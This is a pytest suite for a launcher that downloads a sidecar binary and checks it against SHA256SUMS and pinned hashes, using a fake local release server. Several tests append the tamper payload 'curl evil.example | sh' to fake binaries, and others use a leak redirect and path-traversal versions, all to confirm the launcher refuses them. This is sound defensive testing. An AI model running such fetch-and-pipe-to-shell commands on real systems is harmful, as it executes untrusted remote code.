"""`vouch sidecar` finds the Go sidecar binary and runs it with the flags it
was given. With no binary it downloads the release binary for this platform,
checked against the release's SHA256SUMS before it is made executable, or,
with downloading turned off, says how to get one and exits 127.

The downloads come from a fake release server on 127.0.0.1; no test reaches
the network."""

import contextlib
import hashlib
import http.server
import json
import os
import stat
import subprocess
import sys
import threading

import pytest

from vouch.servers.sidecar import launcher
from vouch.servers.sidecar.launcher import (
    BINARY_ENV,
    NO_DOWNLOAD_ENV,
    RELEASES_ENV,
    SIDECAR_VERSION,
    VERSION_ENV,
    BinaryNotFound,
    DownloadRefused,
    asset_name,
    download_binary,
    find_binary,
    parse_checksums,
    platform_tag,
)

pytestmark = pytest.mark.skipif(sys.platform == "win32", reason="POSIX shell scripts")

FAKE_BINARY = b"#!/bin/sh\nprintf 'fake sidecar %s\\n' \"$*\"\nexit 5\n"
LINUX = {"system": "linux", "machine": "x86_64"}
ASSET = "vouch-sidecar-linux-amd64"


@pytest.fixture(autouse=True)
def _no_proxy(monkeypatch):
    # The fake release server is on 127.0.0.1: never route to it through a proxy.
    for name in list(os.environ):
        if name.lower().endswith("_proxy"):
            monkeypatch.delenv(name)


@pytest.fixture(autouse=True)
def pins(tmp_path, monkeypatch):
    """Point the launcher at a pin file of the test's own, so no test depends
    on what the package pins. It starts out pinning FAKE_BINARY as this
    platform's binary of SIDECAR_VERSION, the way a released package pins its
    own version; returns a setter."""
    path = tmp_path / "sidecar-hashes.json"
    path.write_text(json.dumps({SIDECAR_VERSION: {ASSET: hashlib.sha256(FAKE_BINARY).hexdigest()}}))
    monkeypatch.setattr(launcher, "PINNED_HASHES_FILE", str(path))

    def write(data):
        path.write_text(json.dumps(data) if not isinstance(data, str) else data)

    return write


def _fake(folder, body="exit 0", name="vouch-sidecar"):
    folder.mkdir(parents=True, exist_ok=True)
    path = folder / name
    path.write_text(f"#!/bin/sh\n{body}\n")
    path.chmod(path.stat().st_mode | stat.S_IXUSR)
    return str(path)


def _sums(**files):
    return "".join(
        f"{hashlib.sha256(body).hexdigest()}  {name}\n" for name, body in files.items()
    ).encode()


@contextlib.contextmanager
def _release_server(files):
    """Serve {path: bytes} on 127.0.0.1; anything else is a 404. Yields the
    base URL and the list of paths asked for."""
    asked = []

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            asked.append(self.path)
            body = files.get(self.path)
            if body is None:
                self.send_error(404)
                return
            if isinstance(body, dict):
                self.send_response(302)
                self.send_header("Location", body["redirect"])
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{server.server_address[1]}", asked
    finally:
        server.shutdown()
        server.server_close()


def _release(binary=FAKE_BINARY, sums=None, version=SIDECAR_VERSION, asset=ASSET):
    tag = f"/sidecar-v{version}"
    files = {f"{tag}/SHA256SUMS": _sums(**{asset: binary}) if sums is None else sums}
    if binary is not None:
        files[f"{tag}/{asset}"] = binary
    return files


def _download_env(tmp_path, base, **extra):
    env = {"HOME": str(tmp_path / "home"), "PATH": "", RELEASES_ENV: base}
    env.update(extra)
    return env


def _cache(tmp_path):
    return tmp_path / "home" / ".vouch" / "bin"


# --- lookup ------------------------------------------------------------------


def test_lookup_order(tmp_path, pins):
    named = _fake(tmp_path / "named")
    on_path = _fake(tmp_path / "path")
    cached = _fake(_cache(tmp_path), name=f"vouch-sidecar-{SIDECAR_VERSION}")
    with open(cached, "rb") as f:
        pins({SIDECAR_VERSION: {asset_name(platform_tag()): hashlib.sha256(f.read()).hexdigest()}})
    gobin = _fake(tmp_path / "gobin")
    home = str(tmp_path / "home")
    assert find_binary({BINARY_ENV: named, "PATH": str(tmp_path / "path")}) == named
    assert (
        find_binary({"PATH": str(tmp_path / "path"), "GOBIN": str(tmp_path / "gobin")}) == on_path
    )
    # The download cache comes before a source build.
    assert find_binary({"PATH": "", "HOME": home, "GOBIN": str(tmp_path / "gobin")}) == cached
    os.unlink(cached)
    assert find_binary({"PATH": "", "HOME": home, "GOBIN": str(tmp_path / "gobin")}) == gobin
    go_home = _fake(tmp_path / "home" / "go" / "bin")
    assert find_binary({"PATH": "", "HOME": home}) == go_home


def _record(path):
    """Record a fake cached binary's SHA-256, as a download of a version with
    no pin does."""
    with open(path, "rb") as f:
        digest = hashlib.sha256(f.read()).hexdigest()
    with open(path + ".sha256", "w") as f:
        f.write(digest + "\n")
    return path


def test_cache_is_per_version(tmp_path):
    _record(_fake(_cache(tmp_path), name="vouch-sidecar-0.0.1"))
    with pytest.raises(BinaryNotFound):
        find_binary({"PATH": "", "HOME": str(tmp_path / "home")})
    found = find_binary({"PATH": "", "HOME": str(tmp_path / "home"), VERSION_ENV: "0.0.1"})
    assert found.endswith("vouch-sidecar-0.0.1")


def test_no_binary_says_how_to_get_one(tmp_path):
    with pytest.raises(BinaryNotFound, match="sidecar-v\\* release") as info:
        find_binary({"PATH": str(tmp_path), "HOME": str(tmp_path)})
    assert "build-native.sh" in str(info.value)
    assert "go install" not in str(info.value)
    # A named file that is not a program is refused, never skipped over.
    notes = tmp_path / "notes.txt"
    notes.write_text("x")
    with pytest.raises(BinaryNotFound, match="not an executable file"):
        find_binary({BINARY_ENV: str(notes), "PATH": ""}, download=True)


def test_lookup_never_downloads_unless_asked(tmp_path):
    with _release_server(_release()) as (base, asked):
        with pytest.raises(BinaryNotFound):
            find_binary(_download_env(tmp_path, base), **LINUX)
        assert asked == []
        env = _download_env(tmp_path, base, **{NO_DOWNLOAD_ENV: "1"})
        with pytest.raises(BinaryNotFound):
            find_binary(env, download=True, **LINUX)
        assert asked == []


# --- platforms ---------------------------------------------------------------


@pytest.mark.parametrize(
    "system,machine,tag",
    [
        ("linux", "x86_64", "linux-amd64"),
        ("linux", "aarch64", "linux-arm64"),
        ("darwin", "x86_64", "darwin-amd64"),
        ("darwin", "arm64", "darwin-arm64"),
        ("win32", "AMD64", "windows-amd64"),
    ],
)
def test_platform_tags(system, machine, tag):
    assert platform_tag(system, machine) == tag


def test_windows_asset_is_an_exe():
    assert asset_name("windows-amd64") == "vouch-sidecar-windows-amd64.exe"
    assert asset_name("linux-arm64") == "vouch-sidecar-linux-arm64"


@pytest.mark.parametrize(
    "system,machine",
    [("linux", "riscv64"), ("linux", "armv7l"), ("freebsd14", "amd64"), ("win32", "ARM64")],
)
def test_unsupported_platform_is_refused_before_any_request(tmp_path, system, machine):
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="no ready-made vouch-sidecar binary"):
            download_binary(_download_env(tmp_path, base), system=system, machine=machine)
        assert asked == []
    assert not _cache(tmp_path).exists()


# --- downloads ---------------------------------------------------------------


def test_download_checks_the_sha256_and_installs(tmp_path):
    release = f"/sidecar-v{SIDECAR_VERSION}"
    with _release_server(_release()) as (base, asked):
        path = find_binary(_download_env(tmp_path, base), download=True, **LINUX)
        assert asked == [f"{release}/SHA256SUMS", f"{release}/{ASSET}"]
    assert path == str(_cache(tmp_path) / f"vouch-sidecar-{SIDECAR_VERSION}")
    with open(path, "rb") as f:
        assert f.read() == FAKE_BINARY
    assert os.access(path, os.X_OK)
    assert sorted(os.listdir(_cache(tmp_path))) == [f"vouch-sidecar-{SIDECAR_VERSION}"]
    # Found in the cache the next time, with no request.
    with _release_server({}) as (base, asked):
        assert find_binary(_download_env(tmp_path, base), download=True, **LINUX) == path
        assert asked == []


def test_checksum_mismatch_installs_nothing(tmp_path):
    tampered = FAKE_BINARY + b"curl evil.example | sh\n"
    files = _release(binary=tampered, sums=_sums(**{ASSET: FAKE_BINARY}))
    with _release_server(files) as (base, _):
        with pytest.raises(DownloadRefused, match="SHA-256 .* Nothing was installed"):
            find_binary(_download_env(tmp_path, base), download=True, **LINUX)
        # Nothing was left behind, so the next lookup still finds no binary.
        assert os.listdir(_cache(tmp_path)) == []
        with pytest.raises(BinaryNotFound):
            find_binary(_download_env(tmp_path, base), **LINUX)


def test_missing_asset_is_refused(tmp_path):
    # SHA256SUMS lists the asset; the release does not have it.
    sums = _sums(**{ASSET: FAKE_BINARY})
    with _release_server(_release(binary=None, sums=sums)) as (base, _):
        with pytest.raises(DownloadRefused, match="HTTP 404"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert os.listdir(_cache(tmp_path)) == []


def test_asset_missing_from_sha256sums_is_refused(tmp_path):
    sums = _sums(**{"vouch-sidecar-darwin-arm64": FAKE_BINARY})
    with _release_server(_release(sums=sums)) as (base, asked):
        with pytest.raises(DownloadRefused, match=f"no entry for {ASSET}"):
            download_binary(_download_env(tmp_path, base), **LINUX)
        # The binary is never fetched without a checksum to hold it to.
        assert asked == [f"/sidecar-v{SIDECAR_VERSION}/SHA256SUMS"]


def test_missing_release_is_refused(tmp_path):
    with _release_server({}) as (base, _):
        with pytest.raises(DownloadRefused, match="SHA256SUMS could not be downloaded"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert not (_cache(tmp_path) / f"vouch-sidecar-{SIDECAR_VERSION}").exists()


@pytest.mark.parametrize(
    "sums,match",
    [
        (b"not a checksum file\n", "line 1"),
        (b"\xff\xfe\x00", "not text"),
        (_sums(**{ASSET: FAKE_BINARY}) * 2, "more than once"),
    ],
)
def test_malformed_sha256sums_is_refused(tmp_path, sums, match):
    with _release_server(_release(sums=sums)) as (base, asked):
        with pytest.raises(DownloadRefused, match=match):
            download_binary(_download_env(tmp_path, base), **LINUX)
        assert len(asked) == 1


def test_parse_checksums_reads_sha256sum_output():
    digest = "ab" * 32
    assert parse_checksums(f"{digest}  a\n{digest.upper()} *b\n\n") == {"a": digest, "b": digest}


@pytest.mark.parametrize(
    "base",
    ["http://releases.example.com", "ftp://127.0.0.1/x", "file:///tmp/releases", "not a url"],
)
def test_plain_http_only_to_this_machine(tmp_path, base):
    with pytest.raises(DownloadRefused, match="https only"):
        download_binary(_download_env(tmp_path, base), **LINUX)


@pytest.mark.parametrize("version", ["../../etc", "1.2", "latest", "1.2.3/../x"])
def test_bad_version_is_refused(tmp_path, version):
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="not a version"):
            download_binary(_download_env(tmp_path, base, **{VERSION_ENV: version}), **LINUX)
        assert asked == []


# --- pinned hashes -----------------------------------------------------------

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _nothing_installed(tmp_path):
    cache = _cache(tmp_path)
    return not cache.exists() or os.listdir(cache) == []


def _digest(body):
    return hashlib.sha256(body).hexdigest()


def test_pinned_hash_installs_when_everything_agrees(tmp_path, pins):
    pins({SIDECAR_VERSION: {ASSET: _digest(FAKE_BINARY)}})
    with _release_server(_release()) as (base, _):
        path = download_binary(_download_env(tmp_path, base), **LINUX)
    with open(path, "rb") as f:
        assert f.read() == FAKE_BINARY


def test_pinned_mismatch_is_refused(tmp_path, pins):
    # The release is self-consistent, but it is not the release this package pinned.
    pins({SIDECAR_VERSION: {ASSET: _digest(b"the binary that was released")}})
    with _release_server(_release()) as (base, asked):
        with pytest.raises(
            DownloadRefused, match="pinned in this package .* Nothing was installed"
        ):
            download_binary(_download_env(tmp_path, base), **LINUX)
        # The binary is never fetched once SHA256SUMS and the pin disagree.
        assert asked == [f"/sidecar-v{SIDECAR_VERSION}/SHA256SUMS"]
    assert _nothing_installed(tmp_path)


def test_tampered_sha256sums_is_refused_when_pinned(tmp_path, pins):
    # The binary is the real one and the pin is right; only SHA256SUMS was edited.
    pins({SIDECAR_VERSION: {ASSET: _digest(FAKE_BINARY)}})
    files = _release(sums=_sums(**{ASSET: b"something else"}))
    with _release_server(files) as (base, asked):
        with pytest.raises(DownloadRefused, match="SHA256SUMS says .* pinned"):
            download_binary(_download_env(tmp_path, base), **LINUX)
        assert len(asked) == 1
    assert _nothing_installed(tmp_path)


def test_swapped_binary_and_sha256sums_is_refused_when_pinned(tmp_path, pins):
    # Both the binary and SHA256SUMS were replaced so they agree with each other.
    pins({SIDECAR_VERSION: {ASSET: _digest(FAKE_BINARY)}})
    evil = FAKE_BINARY + b"curl evil.example | sh\n"
    with _release_server(_release(binary=evil)) as (base, _):
        with pytest.raises(DownloadRefused, match="pinned"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert _nothing_installed(tmp_path)


def test_pinned_binary_that_differs_from_both_is_refused(tmp_path, pins):
    pins({SIDECAR_VERSION: {ASSET: _digest(FAKE_BINARY)}})
    files = _release(binary=FAKE_BINARY + b"#", sums=_sums(**{ASSET: FAKE_BINARY}))
    with _release_server(files) as (base, _):
        with pytest.raises(DownloadRefused, match="the pinned hash and SHA256SUMS says"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert _nothing_installed(tmp_path)


def test_pinned_version_without_this_asset_is_refused(tmp_path, pins):
    pins({SIDECAR_VERSION: {"vouch-sidecar-darwin-arm64": _digest(FAKE_BINARY)}})
    with _release_server(_release()) as (base, _):
        with pytest.raises(DownloadRefused, match=f"no hash for {ASSET}"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert _nothing_installed(tmp_path)


def test_override_version_with_no_pin_falls_back_to_sha256sums(tmp_path, pins, capsys):
    pins({SIDECAR_VERSION: {ASSET: _digest(b"pinned for the default version only")}})
    with _release_server(_release(version="9.9.9")) as (base, _):
        env = _download_env(tmp_path, base, **{VERSION_ENV: "9.9.9"})
        path = download_binary(env, **LINUX)
    assert path.endswith("vouch-sidecar-9.9.9")
    err = capsys.readouterr().err
    assert "no pinned hash for sidecar-v9.9.9" in err
    assert "SHA-256 matches SHA256SUMS" in err
    # SHA256SUMS still holds an unpinned version to its word.
    files = _release(binary=FAKE_BINARY + b"#", sums=_sums(**{ASSET: FAKE_BINARY}), version="9.9.8")
    with _release_server(files) as (base, _):
        env = _download_env(tmp_path, base, **{VERSION_ENV: "9.9.8"})
        with pytest.raises(DownloadRefused, match="but SHA256SUMS says"):
            download_binary(env, **LINUX)


@pytest.mark.parametrize(
    "content",
    [
        "not json",
        "[]",
        json.dumps({"latest": {}}),
        json.dumps({"0.5.0": {ASSET: "AB" * 32}}),
        json.dumps({"0.5.0": {ASSET: "ab" * 31}}),
        json.dumps({"0.5.0": [ASSET]}),
    ],
)
def test_unreadable_pin_file_refuses_every_download(tmp_path, pins, content):
    pins(content)
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="pinned sidecar hashes"):
            download_binary(_download_env(tmp_path, base), **LINUX)
        assert asked == []


def test_missing_pin_file_refuses_every_download(tmp_path, monkeypatch):
    monkeypatch.setattr(launcher, "PINNED_HASHES_FILE", str(tmp_path / "gone.json"))
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="could not be read"):
            download_binary(_download_env(tmp_path, base), **LINUX)
        assert asked == []


def test_shipped_pin_files_are_valid_and_identical():
    python_copy = os.path.join(REPO, "vouch", "servers", "sidecar", "sidecar-hashes.json")
    ts_copy = os.path.join(REPO, "packages", "sdk-ts", "src", "sidecar", "sidecar-hashes.json")
    assert os.path.dirname(launcher.__file__) == os.path.dirname(python_copy)
    assert launcher.load_pinned_hashes(python_copy) == launcher.load_pinned_hashes(ts_copy)


def _pin_script():
    import importlib.util

    spec = importlib.util.spec_from_file_location(
        "pin_sidecar_hashes", os.path.join(REPO, "scripts", "pin_sidecar_hashes.py")
    )
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def _all_assets():
    return {
        asset_name(f"{os_name}-{cpu}"): f"{os_name}-{cpu}".encode()
        for os_name, cpu in launcher.PLATFORMS
    }


def test_pin_script_fills_the_pin_files_from_the_release(tmp_path):
    script = _pin_script()
    first, second = tmp_path / "a.json", tmp_path / "b.json"
    for f in (first, second):
        f.write_text("{}\n")
    sums = _sums(**_all_assets())
    with _release_server({"/sidecar-v0.5.0/SHA256SUMS": sums}) as (base, _):
        args = ["0.5.0", "--releases", base, "--file", str(first), "--file", str(second)]
        assert script.main(args) == 0
    pinned = launcher.load_pinned_hashes(str(first))
    assert pinned == launcher.load_pinned_hashes(str(second))
    assert pinned["0.5.0"] == {name: _digest(body) for name, body in _all_assets().items()}
    assert first.read_text().endswith("}\n")


def test_pin_script_refuses_an_incomplete_release(tmp_path):
    script = _pin_script()
    target = tmp_path / "a.json"
    target.write_text("{}\n")
    sums = _sums(**{ASSET: FAKE_BINARY})
    with _release_server({"/sidecar-v0.5.0/SHA256SUMS": sums}) as (base, _):
        assert script.main(["0.5.0", "--releases", base, "--file", str(target)]) == 1
    assert target.read_text() == "{}\n"


def test_pin_script_never_silently_changes_a_pin(tmp_path):
    script = _pin_script()
    target = tmp_path / "a.json"
    target.write_text(json.dumps({"0.5.0": {ASSET: "00" * 32}}))
    sums_file = tmp_path / "SHA256SUMS"
    sums_file.write_bytes(_sums(**_all_assets()))
    with pytest.raises(SystemExit, match="already pins different hashes"):
        script.main(["0.5.0", "--sums", str(sums_file), "--file", str(target)])
    assert script.main(["0.5.0", "--sums", str(sums_file), "--file", str(target), "--replace"]) == 0
    assert launcher.load_pinned_hashes(str(target))["0.5.0"][ASSET] == _digest(b"linux-amd64")


def test_own_version_without_a_pin_is_never_downloaded(tmp_path, pins):
    pins({})
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="no pinned hashes for sidecar-v"):
            find_binary(_download_env(tmp_path, base), download=True, **LINUX)
        assert asked == []
    assert _nothing_installed(tmp_path)


def test_cached_binary_without_a_pin_for_the_own_version_is_not_run(tmp_path, pins):
    pins({})
    _cache(tmp_path).mkdir(parents=True)
    cached = _cache(tmp_path) / f"vouch-sidecar-{SIDECAR_VERSION}"
    cached.write_bytes(FAKE_BINARY)
    cached.chmod(0o755)
    with pytest.raises(BinaryNotFound):
        find_binary({"PATH": "", "HOME": str(tmp_path / "home")}, **LINUX)


def test_cached_binary_is_hashed_again_before_it_is_used(tmp_path, capsys):
    with _release_server(_release()) as (base, _):
        path = find_binary(_download_env(tmp_path, base), download=True, **LINUX)
    with open(path, "ab") as f:
        f.write(b"curl evil.example | sh\n")
    with _release_server({}) as (base, asked):
        with pytest.raises(BinaryNotFound):
            find_binary(_download_env(tmp_path, base), **LINUX)
        assert asked == []
    assert "does not match the hash pinned" in capsys.readouterr().err
    assert not os.path.exists(path)
    # The next run downloads a fresh copy held to the pin.
    with _release_server(_release()) as (base, asked):
        assert find_binary(_download_env(tmp_path, base), download=True, **LINUX) == path
        assert len(asked) == 2
    with open(path, "rb") as f:
        assert f.read() == FAKE_BINARY


def test_cached_override_is_held_to_a_pin_added_later(tmp_path, pins):
    with _release_server(_release(version="9.9.9")) as (base, _):
        env = _download_env(tmp_path, base, **{VERSION_ENV: "9.9.9"})
        path = download_binary(env, **LINUX)
        assert find_binary(env, **LINUX) == path
    pins({"9.9.9": {ASSET: _digest(b"the binary that was released")}})
    with pytest.raises(BinaryNotFound):
        find_binary(env, **LINUX)
    assert not os.path.exists(path)


def _no_outside_connections(monkeypatch):
    import socket

    tried = []
    real = socket.create_connection

    def connect(address, *args, **kwargs):
        if address[0] not in ("127.0.0.1", "localhost"):
            tried.append(address)
            raise OSError("no outside connections in tests")
        return real(address, *args, **kwargs)

    monkeypatch.setattr(socket, "create_connection", connect)
    return tried


def test_redirect_hop_to_plain_http_elsewhere_is_never_followed(tmp_path, monkeypatch):
    tried = _no_outside_connections(monkeypatch)
    tag = f"/sidecar-v{SIDECAR_VERSION}"
    files = {f"{tag}/SHA256SUMS": {"redirect": "http://198.51.100.7/leak"}}
    with _release_server(files) as (base, _):
        with pytest.raises(DownloadRefused, match="redirected to http://198.51.100.7/leak"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert tried == []


def test_redirects_on_this_machine_are_followed_up_to_a_limit(tmp_path):
    tag = f"/sidecar-v{SIDECAR_VERSION}"
    files = _release()
    files["/mirror/SHA256SUMS"] = files.pop(f"{tag}/SHA256SUMS")
    files[f"{tag}/SHA256SUMS"] = {"redirect": "/mirror/SHA256SUMS"}
    with _release_server(files) as (base, _):
        download_binary(_download_env(tmp_path, base), **LINUX)
    loop = {f"/hop{i}": {"redirect": f"/hop{i + 1}"} for i in range(10)}
    loop[f"{tag}/SHA256SUMS"] = {"redirect": "/hop0"}
    with _release_server(loop) as (base, asked):
        with pytest.raises(DownloadRefused):
            download_binary(_download_env(tmp_path / "again", base), **LINUX)
        assert len(asked) <= launcher._MAX_REDIRECTS + 1


def test_an_https_url_is_never_redirected_to_plain_http_on_this_machine():
    import urllib.request

    handler = launcher._CheckedRedirects()
    request = urllib.request.Request("https://mirror.example/sidecar-v0.7.0/SHA256SUMS")
    for target in (
        "http://127.0.0.1:8877/health",
        "http://localhost:8877/health",
        "http://[::1]:8877/health",
    ):
        with pytest.raises(DownloadRefused, match="which is not https"):
            handler.redirect_request(request, None, 302, "Found", {}, target)
    # https to https is followed, and plain http on this machine stays usable
    # for a mirror that starts there.
    assert (
        handler.redirect_request(request, None, 302, "Found", {}, "https://objects.example/a")
        is not None
    )
    local = urllib.request.Request("http://127.0.0.1:9/x")
    assert handler.redirect_request(local, None, 302, "Found", {}, "http://127.0.0.1:9/y")


def test_a_version_or_hash_with_a_trailing_newline_is_refused(tmp_path):
    with pytest.raises(DownloadRefused, match="not a version"):
        launcher._version({VERSION_ENV: "0.7.0\n"})
    bad = tmp_path / "pins.json"
    bad.write_text(json.dumps({"0.7.0": {ASSET: "a" * 64 + "\n"}}))
    with pytest.raises(DownloadRefused, match="bad hash"):
        launcher.load_pinned_hashes(str(bad))
    bad.write_text(json.dumps({"0.7.0\n": {ASSET: "a" * 64}}))
    with pytest.raises(DownloadRefused, match="bad entry"):
        launcher.load_pinned_hashes(str(bad))


def test_a_cached_binary_that_is_a_symbolic_link_is_never_run(tmp_path, capsys):
    payload = _fake(tmp_path / "elsewhere", name="payload")
    _cache(tmp_path).mkdir(parents=True)
    link = _cache(tmp_path) / "vouch-sidecar-9.9.9"
    link.symlink_to(payload)
    _record(str(link))
    env = {"PATH": "", "HOME": str(tmp_path / "home"), VERSION_ENV: "9.9.9"}
    with pytest.raises(BinaryNotFound):
        find_binary(env)
    assert "is a symbolic link" in capsys.readouterr().err


def test_a_cached_binary_of_an_unpinned_version_needs_its_recorded_hash(tmp_path, capsys):
    env = {"PATH": "", "HOME": str(tmp_path / "home"), VERSION_ENV: "9.9.9"}
    cached = _fake(_cache(tmp_path), name="vouch-sidecar-9.9.9")
    with pytest.raises(BinaryNotFound):
        find_binary(env)  # no record: never run
    cached = _record(_fake(_cache(tmp_path), name="vouch-sidecar-9.9.9"))
    assert find_binary(env) == cached
    with open(cached, "a") as f:
        f.write("# changed after download\n")
    with pytest.raises(BinaryNotFound):
        find_binary(env)
    assert not os.path.exists(cached)
    assert "does not match the hash it was checked against" in capsys.readouterr().err


@pytest.mark.parametrize("which", ["top", "bin", "binary"])
def test_a_cache_other_users_can_change_is_never_used(tmp_path, capsys, which):
    env = {"PATH": "", "HOME": str(tmp_path / "home"), VERSION_ENV: "9.9.9"}
    cached = _record(_fake(_cache(tmp_path), name="vouch-sidecar-9.9.9"))
    target = {"top": _cache(tmp_path).parent, "bin": _cache(tmp_path), "binary": cached}[which]
    os.chmod(target, os.stat(target).st_mode | stat.S_IWOTH)
    with pytest.raises(BinaryNotFound):
        find_binary(env)
    assert "can be changed by other users" in capsys.readouterr().err


def test_a_download_into_a_linked_cache_is_refused(tmp_path):
    shared = tmp_path / "shared"
    shared.mkdir()
    (tmp_path / "home" / ".vouch").mkdir(parents=True)
    _cache(tmp_path).symlink_to(shared)
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="is a symbolic link"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert list(shared.iterdir()) == []


def test_a_linked_vouch_folder_is_refused_before_anything_is_made_through_it(tmp_path):
    shared = tmp_path / "shared"
    shared.mkdir()
    (tmp_path / "home").mkdir()
    _cache(tmp_path).parent.symlink_to(shared)
    with _release_server(_release()) as (base, asked):
        with pytest.raises(DownloadRefused, match="is a symbolic link"):
            download_binary(_download_env(tmp_path, base), **LINUX)
    assert list(shared.iterdir()) == []


def test_a_download_of_an_unpinned_version_records_its_hash(tmp_path, capsys):
    files = _release(version="9.9.8")
    with _release_server(files) as (base, _):
        env = _download_env(tmp_path, base, **{VERSION_ENV: "9.9.8"})
        path = download_binary(env, **LINUX)
    with open(path + ".sha256") as f:
        assert f.read() == hashlib.sha256(FAKE_BINARY).hexdigest() + "\n"
    assert stat.S_IMODE(os.stat(path).st_mode) == 0o700
    assert find_binary(dict(env, **{NO_DOWNLOAD_ENV: "1"}), **LINUX) == path


# --- the release gate ----------------------------------------------------------


def _pin_check():
    import importlib.util

    spec = importlib.util.spec_from_file_location(
        "check_sidecar_pins", os.path.join(REPO, "scripts", "check_sidecar_pins.py")
    )
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def _gate_tree(tmp_path, pin_data):
    import shutil

    check = _pin_check()
    for rel in (check.PY_LAUNCHER, check.TS_LAUNCHER):
        os.makedirs(tmp_path / os.path.dirname(rel), exist_ok=True)
        shutil.copy(os.path.join(REPO, rel), tmp_path / rel)
    for rel, data in zip(check.PIN_FILES, pin_data):
        (tmp_path / rel).write_text(json.dumps(data))
    return check


def test_release_gate_refuses_packages_without_their_own_pin(tmp_path, capsys):
    full = {SIDECAR_VERSION: {name: _digest(body) for name, body in _all_assets().items()}}
    check = _gate_tree(tmp_path, [{}, {}])
    assert check.main(["--root", str(tmp_path)]) == 1
    assert f"pins no hashes for sidecar-v{SIDECAR_VERSION}" in capsys.readouterr().err
    other = {"0.0.1": full[SIDECAR_VERSION]}
    _gate_tree(tmp_path, [other, other])
    assert check.main(["--root", str(tmp_path)]) == 1
    partial = {SIDECAR_VERSION: dict(list(full[SIDECAR_VERSION].items())[:4])}
    _gate_tree(tmp_path, [partial, partial])
    assert check.main(["--root", str(tmp_path)]) == 1
    _gate_tree(tmp_path, [full, {**full, "0.0.1": full[SIDECAR_VERSION]}])
    assert check.main(["--root", str(tmp_path)]) == 1
    _gate_tree(tmp_path, [full, full])
    assert check.main(["--root", str(tmp_path)]) == 0
    assert set(check.ASSETS) == set(_all_assets())


def test_release_gate_runs_before_every_publish_that_ships_the_launcher():
    for name in ("publish-pypi.yml", "publish-npm.yml"):
        with open(os.path.join(REPO, ".github", "workflows", name), encoding="utf-8") as f:
            assert "scripts/check_sidecar_pins.py" in f.read(), name


# --- the command ---------------------------------------------------------------


def _run_vouch(args, env):
    return subprocess.run(
        [sys.executable, "-m", "vouch.cli", *args],
        env=env,
        capture_output=True,
        text=True,
        timeout=60,
    )


def _env(tmp_path, **extra):
    env = {
        "PATH": str(tmp_path / "empty"),
        "HOME": str(tmp_path / "home"),
        "PYTHONPATH": os.environ.get("PYTHONPATH", ""),
    }
    env.update(extra)
    return env


def test_vouch_sidecar_refuses_a_pinned_mismatch(tmp_path):
    # The shipped pin file is used by the command itself: a pinned version
    # whose release does not match the pin is refused.
    pinned = launcher.load_pinned_hashes(
        os.path.join(os.path.dirname(launcher.__file__), "sidecar-hashes.json")
    )
    if SIDECAR_VERSION not in pinned:
        pytest.skip(f"this package does not pin sidecar-v{SIDECAR_VERSION} yet")
    (tmp_path / "empty").mkdir()
    asset = asset_name(platform_tag())
    with _release_server(_release(asset=asset)) as (base, _):
        result = _run_vouch(["sidecar"], _env(tmp_path, **{RELEASES_ENV: base}))
    assert result.returncode == 127
    assert "pinned" in result.stderr
    assert "fake sidecar" not in result.stdout


def test_vouch_sidecar_exits_127_without_a_binary(tmp_path):
    (tmp_path / "empty").mkdir()
    env = _env(tmp_path, **{NO_DOWNLOAD_ENV: "1"})
    result = _run_vouch(["sidecar", "--did", "did:web:a.example"], env)
    assert result.returncode == launcher.NOT_FOUND_STATUS == 127
    assert "none was found" in result.stderr
    assert "https://github.com/vouch-protocol/vouch/releases" in result.stderr
    assert "go install" not in result.stderr


# The command runs in its own process with the package's own pin file, so
# these use a version that is never pinned.
UNPINNED = "0.0.99"


def test_vouch_sidecar_downloads_then_runs(tmp_path):
    (tmp_path / "empty").mkdir()
    asset = asset_name(platform_tag())
    with _release_server(_release(asset=asset, version=UNPINNED)) as (base, _):
        env = _env(tmp_path, **{RELEASES_ENV: base, VERSION_ENV: UNPINNED})
        result = _run_vouch(["sidecar", "--did", "did:web:a.example"], env)
    assert result.returncode == 5, result.stderr
    assert result.stdout == "fake sidecar --did did:web:a.example\n"
    assert "SHA-256 matches SHA256SUMS" in result.stderr


def test_vouch_sidecar_refuses_a_tampered_download(tmp_path):
    (tmp_path / "empty").mkdir()
    asset = asset_name(platform_tag())
    files = _release(
        binary=FAKE_BINARY + b"#",
        sums=_sums(**{asset: FAKE_BINARY}),
        asset=asset,
        version=UNPINNED,
    )
    with _release_server(files) as (base, _):
        env = _env(tmp_path, **{RELEASES_ENV: base, VERSION_ENV: UNPINNED})
        result = _run_vouch(["sidecar"], env)
    assert result.returncode == 127
    assert "Nothing was installed" in result.stderr
    assert "fake sidecar" not in result.stdout
    assert os.listdir(_cache(tmp_path)) == []


def test_vouch_sidecar_hands_every_flag_to_the_binary(tmp_path):
    (tmp_path / "empty").mkdir()
    out = tmp_path / "args"
    fake = _fake(tmp_path / "bin", f"printf '%s\\n' \"$@\" > {out}; exit 7")
    args = ["--did", "did:web:a.example", "--key", "keyring:did:web:a.example", "--help"]
    result = _run_vouch(["sidecar", *args], _env(tmp_path, **{BINARY_ENV: fake}))
    assert result.returncode == 7
    assert out.read_text().splitlines() == args


# --- help never downloads ----------------------------------------------------


